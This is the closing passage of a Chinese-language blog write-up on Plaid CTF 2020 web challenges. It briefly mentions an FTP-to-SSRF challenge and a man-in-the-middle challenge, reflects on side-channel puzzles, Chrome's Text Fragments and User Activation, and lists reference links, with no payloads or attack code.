{% twitter <https://twitter.com/wupco1996/status/1226938811147522060> %}

### Other Web Challanges

这次比赛的 Web 都比较有意思，[Contrived Web Problem](https://zeddyu.github.io/2020/04/20/Plaid-CTF-2020-Web-1/) 是一道 FTP 到 SSRF 的利用链，wp 可以看我的博客，但是只有英文部分，并且没有完整的 payload ，只聊了聊大致的思路，而且英文水平可能比较拙，不知道以后自己有没有空写中文的，自己也不太确定。 Mooz Chat 听 @wupco 师傅说是一个中间人劫持的 web 题，（太强大了，需要逆向，表示单凭自己弄不了），但是中间人劫持的题目确实令人耳目一新！如果师傅们有相关的思路或者 wp 欢迎一起交流！

### Conclusion

这次比赛的题个人觉得还是比较偏“侧信道”的，这类的题目我都觉得非常好玩，因为不同于传统的 Web 攻击，还通常引入了很多比较新的理念与攻击链，虽然 User Activation 相关的部分还没有完全弄明白，而且这个题作者还是故意引入的 uBlock 来协助我们做题，也算是比较的友好了，只不过可能我们没有完全 Get 到出题人的点。所以这次比赛对我而言更让人觉得耳目一新的是 Chrome 新特性 Text Fragemnts ，让人研究的更多的是 User Activation 。

虽然这种题目对于实战可能显得鸡肋，甚至“毫无作用”，但是这类题目我觉得打开了自己的视野，让我关注到了更多新东西，更何况这类的题目在国内还是很少见到的，毕竟弄这类题目，从主要攻击链构造到细节设置都需要精心的揣摩与推敲，更何况是“侧信道”的题目，没有深厚的技术积淀出不来这类让全球大部分 CTFer 爆零的高难度的题目，也希望国内以后能出现一些这类高质量的题目吧。

## References

[User Activation v2](https://www.chromestatus.com/feature/5722065667620864)

[User Activation v2 (UAv2)](https://mustaqahmed.github.io/user-activation-v2/)

[Making user activation consistent across APIs](https://developers.google.com/web/updates/2019/01/user-activation)

[Existing Chrome APIs using user gestures](https://docs.google.com/document/d/1mcxB5J_u370juJhSsmK0XQONG2CIE3mvu827O-Knw_Y/edit#heading=h.hy5wkxbrpq6o)

[JS API for querying User Activation](https://github.com/dtapuska/useractivation)

[Activation Transfer through postMessages](https://mustaqahmed.github.io/user-activation-delegation/)
